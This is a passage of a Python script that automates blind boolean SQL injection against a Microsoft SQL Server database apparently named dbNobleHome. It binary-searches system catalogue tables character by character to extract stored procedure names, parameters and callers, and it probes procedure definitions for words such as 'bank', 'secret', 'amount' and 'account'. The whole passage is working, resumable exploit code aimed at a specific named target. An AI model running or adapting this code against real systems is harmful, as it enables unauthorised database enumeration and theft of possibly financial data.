            mid = (lo + hi) // 2
            r = probe_bool(p_pasc_le2(oid, prev, pos, mid), tagp + '_C%d' % mid)
            if r is None:
                raise StopRun('ERR')
            if r:
                hi = mid
            else:
                lo = mid + 1
        nm += chr(lo)
    r = probe_bool(p_pver2(oid, nm), tagp + '_V')
    if r is None:
        raise StopRun('ERR')
    if r:
        names.append(nm)
        node['verified'] = True
        save_state()
        print('PARAM_VERIFY %s %s' % (tagp, nm))
        return nm
    node['fail'] = nm
    print('PARAM_FAIL %s' % tagp)
    return None


def _name_extract_oid(oid, node, tagp):
    nm = node.get('name')
    if nm:
        return nm
    if node.get('len'):
        L = node['len']
    else:
        lo, hi = 1, 60
        while lo < hi:
            mid = (lo + hi) // 2
            r = probe_bool("(SELECT LEN(name) FROM [dbNobleHome].sys.objects WHERE object_id=%d)<=%d" % (oid, mid), tagp + '_LEN%d' % mid)
            if r is None:
                raise StopRun('ERR')
            if r:
                hi = mid
            else:
                lo = mid + 1
        L = lo
        node['len'] = L
        save_state()
    if L == 28 and not node.get('name') and not node.get('canddone'):
        for c in CANDS28:
            r = probe_bool("(SELECT COUNT(*) FROM [dbNobleHome].sys.objects WHERE object_id=%d AND name=N'%s')>0" % (oid, c), tagp + '_CAND_' + c[-4:])
            if r is None:
                raise StopRun('ERR')
            if r:
                node['name'] = c
                node['prefix'] = c
                save_state()
                print('OBJNAME_CAND %s %s' % (tagp, c))
                return c
        node['canddone'] = True
        save_state()
    cur = node.get('prefix', '')
    for pos in range(len(cur) + 1, L + 1):
        lo2, hi2 = 32, 126
        while lo2 < hi2:
            mid2 = (lo2 + hi2) // 2
            r = probe_bool("(SELECT ASCII(SUBSTRING(name,%d,1)) FROM [dbNobleHome].sys.objects WHERE object_id=%d)<=%d" % (pos, oid, mid2), tagp + '_C%d_%d' % (pos, mid2))
            if r is None:
                raise StopRun('ERR')
            if r:
                hi2 = mid2
            else:
                lo2 = mid2 + 1
        cur += chr(lo2)
        node['prefix'] = cur
        save_state()
    node['name'] = cur
    save_state()
    print('OBJNAME %s %s' % (tagp, cur))
    return cur


def phase_caller_ext():
    c = state['caller']
    if not (c.get('exists') is True or c.get('err') is True):
        return
    e = c.setdefault('ext', {})
    if e.get('done'):
        return
    if 'dep_r' not in e:
        r = probe_bool(p_dep_r_sp(), 'DEPREF')
        if r is None:
            raise StopRun('ERR')
        e['dep_r'] = bool(r)
        save_state()
        print('DEPREF %s' % e['dep_r'])
    oid = e.get('oid')
    if not oid and e.get('dep_r'):
        if 'lo' not in e:
            e['lo'] = 0
            e['hi'] = 2147483647
        lo, hi = e['lo'], e['hi']
        while lo < hi:
            mid = (lo + hi) // 2
            r = probe_bool(p_dep_r_rid_le(mid), 'DEPRID%d' % mid)
            if r is None:
                raise StopRun('ERR')
            if r:
                hi = mid
            else:
                lo = mid + 1
            e['lo'], e['hi'] = lo, hi
            save_state()
        cand = lo
        r = probe_bool(p_dep_r_rid_v(cand), 'DEPRIDV')
        if r is None:
            raise StopRun('ERR')
        if r:
            e['oid'] = cand
            e['oid_src'] = 'dep_ref'
            save_state()
            print('CALLER_OID_DEP %d' % cand)
    if not e.get('oid'):
        e['fail'] = True
        c['exists_done'] = True
        save_state()
        print('CALLER_OID_FAIL')
        return
    oid = e['oid']
    ty = e.setdefault('type', {})
    for kind in ('procedures', 'views', 'triggers'):
        if kind not in ty:
            r = probe_bool(p_otype(oid, kind), 'CALLERT_' + kind)
            if r is None:
                raise StopRun('ERR')
            ty[kind] = bool(r)
            save_state()
    dk = e.setdefault('kw', {})
    for kk in CALLER_KWS:
        if kk in dk:
            continue
        r = probe_bool(p_odef_kw(oid, kk), 'CALLERKW_' + kk)
        if r is None:
            raise StopRun('ERR')
        dk[kk] = bool(r)
        save_state()
        print('CALLERKW %s %s' % (kk, dk[kk]))
    pm = e.setdefault('params', {})
    if 'exists' not in pm:
        r = probe_bool(p_pcnt_oid(oid), 'CALLERPCNT')
        if r is None:
            raise StopRun('ERR')
        pm['exists'] = bool(r)
        save_state()
    if pm.get('exists'):
        cd = pm.setdefault('cands', {})
        for nm in CALLER_PARAM_CANDS:
            if nm in cd:
                continue
            r = probe_bool(p_pver2(oid, nm), 'CALLERPV_' + nm.strip('@'))
            if r is None:
                raise StopRun('ERR')
            cd[nm] = bool(r)
            save_state()
            print('CALLERPV %s %s' % (nm, cd[nm]))
    if not e.get('name'):
        _name_extract_oid(oid, e, 'CALLERN')
    e['done'] = True
    c['exists_done'] = True
    save_state()
    print('CALLER_EXT_DONE oid=%d name=%s' % (oid, e.get('name')))


def phase_multi_ext():
    m = state['multi2']
    if not m.get('exists'):
        return
    e = m.setdefault('ext', {})
    if e.get('done'):
        return
    if 'dep_r' not in e:
        r = probe_bool(p_dep_ne_ex(), 'DEPNE')
        if r is None:
            raise StopRun('ERR')
        e['dep_r'] = bool(r)
        save_state()
        print('DEPNE %s' % e['dep_r'])
    oid = e.get('oid')
    if not oid and e.get('dep_r'):
        if 'lo' not in e:
            e['lo'] = 0
            e['hi'] = 2147483647
        lo, hi = e['lo'], e['hi']
        while lo < hi:
            mid = (lo + hi) // 2
            r = probe_bool(p_dep_ne_le(mid), 'DEPNE%d' % mid)
            if r is None:
                raise StopRun('ERR')
            if r:
                hi = mid
            else:
                lo = mid + 1
            e['lo'], e['hi'] = lo, hi
            save_state()
        cand = lo
        r = probe_bool(p_dep_ne_v(cand), 'DEPNEV')
        if r is None:
            raise StopRun('ERR')
        if r:
            e['oid'] = cand
            e['oid_src'] = 'dep_ne'
            save_state()
            print('MULTI_OID_DEP %d' % cand)
    if not e.get('oid'):
        e['fail'] = True
        save_state()
        print('MULTI_OID_FAIL')
        return
    oid = e['oid']
    ty = e.setdefault('type', {})
    for kind in ('procedures', 'views', 'triggers'):
        if kind not in ty:
            r = probe_bool(p_otype(oid, kind), 'MULTIT_' + kind)
            if r is None:
                raise StopRun('ERR')
            ty[kind] = bool(r)
            save_state()
    dk = e.setdefault('kw', {})
    for kk in CALLER_KWS:
        if kk in dk:
            continue
        r = probe_bool(p_odef_kw(oid, kk), 'MULTIKW_' + kk)
        if r is None:
            raise StopRun('ERR')
        dk[kk] = bool(r)
        save_state()
    if not e.get('name'):
        _name_extract_oid(oid, e, 'MULTIN')
    e['done'] = True
    save_state()
    print('MULTI_EXT_DONE oid=%d name=%s' % (oid, e.get('name')))




def phase_kw_obj():
    objs = []
    for o in [SPOID_NUM, (state.get('multi2', {}).get('ext') or {}).get('oid'), (state.get('caller', {}).get('ext') or {}).get('oid')]:
        if o and o not in objs:
            objs.append(o)
    if not objs:
        return
    d = state.setdefault('kw_obj', {})
    for o in objs:
        od = d.setdefault(str(o), {})
        for kw in ['bank', 'secret', 'amount', 'status', 'account']:
            if kw in od:
                continue
            r = probe_bool(p_odef_kw(o, kw), 'OKW_%s_%d' % (kw, o))
            if r is None:
                raise StopRun('ERR')
            od[kw] = bool(r)
            save_state()
            print('OKW %d %s %s' % (o, kw, od[kw]))


def phase_multi_params():
    e = (state.get('multi2') or {}).get('ext') or {}
    oid = e.get('oid')
    if not oid:
        return
    e = state['multi2'].setdefault('ext', {})
    d = e.setdefault('param_cand', {})
    if 'has' not in d:
        r = probe_bool('(SELECT COUNT(*) FROM [dbNobleHome].sys.parameters WHERE object_id=%d)>0' % oid, 'MP_HAS')
        if r is None:
            raise StopRun('ERR')
        d['has'] = bool(r)
        save_state()
        print('MP_HAS %s' % d['has'])
    if not d.get('has'):
        return
    for p in ['@userId','@acceptLanguage','@openSaleOid','@policyAgentOid','@active','@oid','@status','@amount','@accOid','@id','@salePolicyOid','@policyId']:
        if p in d:
            continue
        r = probe_bool("(SELECT COUNT(*) FROM [dbNobleHome].sys.parameters WHERE object_id=%d AND name=N'%s')>0" % (oid, p), 'MP_' + p.lstrip('@'))
        if r is None:
            raise StopRun('ERR')
        d[p] = bool(r)
        save_state()
        print('MP %s %s' % (p, r))


def phase_caller_en():
    c = state.setdefault('caller', {})
    if 'exists_en' in c:
        return
    r = probe_bool("(SELECT COUNT(*) FROM [dbNobleHome].sys.sql_expression_dependencies WHERE referenced_entity_name=N'sp_open_sale_policy_commission_set')>0", 'CALLER_EN')
    if r is None:
        raise StopRun('ERR')
    c['exists_en'] = bool(r)
    save_state()
    print('CALLER_EN %s' % r)


def is_done():
    sp = state.get('sp', {})
    total = (sp.get('cnt') or {}).get('total')
    if total is None:
        return False
    if total > 2:
        ex = sp.get('ext') or {}
        if not (ex.get('done') or ex.get('fail')):
            return False
    c = state.get('caller') or {}
    if not c.get('exists_done'):
        return False
    k = state.get('kw', {}).get(TBL, {})
    if any(x not in k for x in KWS):
        return False
    if not (state.get('multi2') or {}).get('done'):
        return False
    for db in OTHER_DBS:
        if db not in state.get('cross', {}):
            return False
    return True


stop_reason = None
try:
    phase_gate()
    phase_sp_cnt()
    if (state['sp'].get('cnt') or {}).get('total', 0) > 2:
        phase_sp_cand()
        phase_param_cand2()
        phase_sp_oid()
        if (state.get('sp_oid') or {}).get('oid'):
            phase_sp_extract()
    phase_kw()
    phase_caller()
    phase_multi()
    phase_cross()
    phase_caller_ext()
    phase_multi_params()
    phase_caller_en()
    phase_kw_obj()
    phase_multi_ext()
    phase_kw_obj()
except StopRun as e:
    stop_reason = e.reason
except Exception as e:
    stop_reason = 'exc:' + type(e).__name__ + ':' + str(e)[:200]

save_state()
print('SUMMARY ' + json.dumps({
    'run_seq': RUN_SEQ,
    'n': N,
    'stop': stop_reason,
    'gate': state.get('gate'),
    'sp_cnt': state['sp'].get('cnt'),
    'sp_cands': [k for k, v in (state['sp'].get('cands') or {}).items() if v],
    'sp_oid': state.get('sp_oid'),
    'sp_ext': {k: v for k, v in (state['sp'].get('ext') or {}).items() if k != 'cur'},
    'caller': state.get('caller'),
    'caller_ext': (state.get('caller') or {}).get('ext'),
    'kw': state.get('kw'),
    'multi2': state.get('multi2'),
    'multi2_ext': (state.get('multi2') or {}).get('ext'),
    'spcand2_hits': [k for k, v in (state.get('spcand2') or {}).items() if v],
    'cross': state.get('cross'),
    'err500': len(state.get('err500', [])),
}, ensure_ascii=False))
print('ALL_DONE=%s' % is_done())
print('DONE')
